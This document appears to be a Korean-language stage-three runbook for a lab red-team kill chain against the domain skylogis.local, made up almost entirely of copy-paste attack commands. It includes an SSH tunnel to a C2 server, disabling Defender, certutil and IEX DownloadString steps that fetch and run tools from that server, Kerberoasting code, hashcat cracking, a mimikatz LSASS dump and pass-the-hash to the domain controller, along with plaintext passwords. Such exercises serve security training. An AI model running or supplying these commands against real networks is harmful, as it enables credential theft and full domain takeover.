# Stage 3 — 복붙 명령어 모음

> Stage 2 SKY-PC01 셸이 살아 있어야 한다. 순서대로 복사-붙여넣기.

---

## 0. RDP 접속 (Kali)

SSH 터널에 RDP 포워딩 포함:

```
ssh -N -R 0.0.0.0:4444:localhost:4444 -L 3389:10.20.20.10:3389 -i ~/.ssh/id_ed25519 ubuntu@43.201.74.223
```

새 터미널에서 RDP:

```
xfreerdp /v:127.0.0.1 /u:emp-014 /d:SKYLOGIS /p:'SkyUser14!' /dynamic-resolution /cert:ignore /sec:tls
```

---

## 1. Defender 비활성화 + 도구 다운로드 (SKY-PC01)

> RDP 세션 또는 VM 콘솔에서. Windows 보안 → 바이러스 및 위협 방지 → 실시간 보호 끄기.

관리자 cmd에서 Windows Update도 중지:

```
net stop wuauserv
sc config wuauserv start=disabled
```

C2 EC2에서 HTTP 서버 (Kali에서):

```
ssh -i ~/.ssh/id_ed25519 ubuntu@43.201.74.223 "cd /tmp && python3 -m http.server 8080 &"
```

SharpHound·mimikatz 다운로드 (SKY-PC01 cmd):

```
certutil -urlcache -split -f http://10.30.10.20:8080/SharpHound.exe C:\Users\EMP-014\Downloads\SharpHound.exe
certutil -urlcache -split -f http://10.30.10.20:8080/mimikatz.exe C:\Users\EMP-014\Downloads\mimikatz.exe
```

---

## 2. SharpHound AD 수집 (SKY-PC01 cmd)

```
mkdir C:\Users\Public\BloodHound
"C:\Users\EMP-014\Downloads\SharpHound.exe" -c All --outputdirectory C:\Users\Public\BloodHound
```

```
dir C:\Users\Public\BloodHound\*.zip
```

---

## 3. Kerberoasting — PowerShell (SKY-PC01)

> Rubeus 없이 PowerShell로 TGS 요청.

PowerShell 열고:

```powershell
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "HTTP/sky-test01.skylogis.local"
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "backup/SKY-DC01.skylogis.local"
```

TGS를 hashcat 형식으로 추출:

```powershell
$SPNs = @("HTTP/sky-test01.skylogis.local","backup/SKY-DC01.skylogis.local")
foreach ($spn in $SPNs) {
    $ticket = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $spn
    $bytes = $ticket.GetRequest()
    $hex = [BitConverter]::ToString($bytes) -replace '-'
    Write-Output "SPN: $spn"
    Write-Output $hex
    Write-Output "---"
}
```

또는 Invoke-Kerberoast 사용 (PowerView):

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://10.30.10.20:8080/Invoke-Kerberoast.ps1')
Invoke-Kerberoast -OutputFormat Hashcat | Select-Object -ExpandProperty Hash | Out-File C:\Users\Public\tgs.txt
type C:\Users\Public\tgs.txt
```

---

## 4. hashcat 오프라인 크랙 (Kali)

TGS 해시를 Kali로 복사 (복사-붙여넣기 또는 base64):

```
hashcat -m 13100 /tmp/tgs.txt /usr/share/wordlists/rockyou.txt --force --potfile-disable -o /tmp/cracked.txt
```

```
cat /tmp/cracked.txt
```

기대 결과:

| 계정 | 비밀번호 |
|------|----------|
| EMP-011 | Password1 |
| svc_backup | Qwerty123 |

---

## 5. 권한 상승 — EMP-011 runas (SKY-PC01)

> EMP-011은 GG_ITOps 소속 → 로컬 Administrators 그룹.

```
runas /user:SKYLOGIS\EMP-011 cmd.exe
```

> 비밀번호 입력: Password1

---

## 6. Mimikatz LSASS 덤프 (SKY-PC01 — EMP-011 관리자 cmd)

```
"C:\Users\EMP-014\Downloads\mimikatz.exe"
```

mimikatz 콘솔에서:

```
privilege::debug
sekurlsa::logonpasswords
```

> svc_backup의 NTLM 해시, Administrator 해시 확인.

---

## 7. Pass-the-Hash → DC (SKY-PC01 — mimikatz)

```
sekurlsa::pth /user:svc_backup /domain:skylogis.local /ntlm:<해시>
```

PtH 세션 cmd에서:

```
dir \\SKY-DC01\C$
whoami
```

> `skylogis\svc_backup` + DC C$ 접근 성공 = DA 세션 획득.

---

## 완료 확인

- [ ] SharpHound 수집 완료
- [ ] Kerberoasting: EMP-011, svc_backup TGS 획득
- [ ] hashcat 크랙: 두 계정 비밀번호 확보
- [ ] EMP-011 runas → 로컬 관리자 권한 획득
- [ ] Mimikatz LSASS 덤프 → NTLM 해시 확보
- [ ] PtH로 SKY-DC01 접근 성공 (DA 세션)
- [ ] 시각 기록 (각 행위별 UTC 타임스탬프)

---

## 참고: 네트워크 사전 설정

Stage 2의 네트워크 설정이 모두 완료되어 있어야 한다. 추가로:

### C2 EC2에 도구 업로드 (Kali)

```
scp -i ~/.ssh/id_ed25519 ~/skylogis-killchain/tools/SharpHound.exe ubuntu@43.201.74.223:/tmp/
scp -i ~/.ssh/id_ed25519 ~/skylogis-killchain/tools/mimikatz.exe ubuntu@43.201.74.223:/tmp/
```

### RDP 접속용 사전 설정

Stage 2 COMMANDS.md 하단의 pfSense·SKY-PC01 설정 참조.
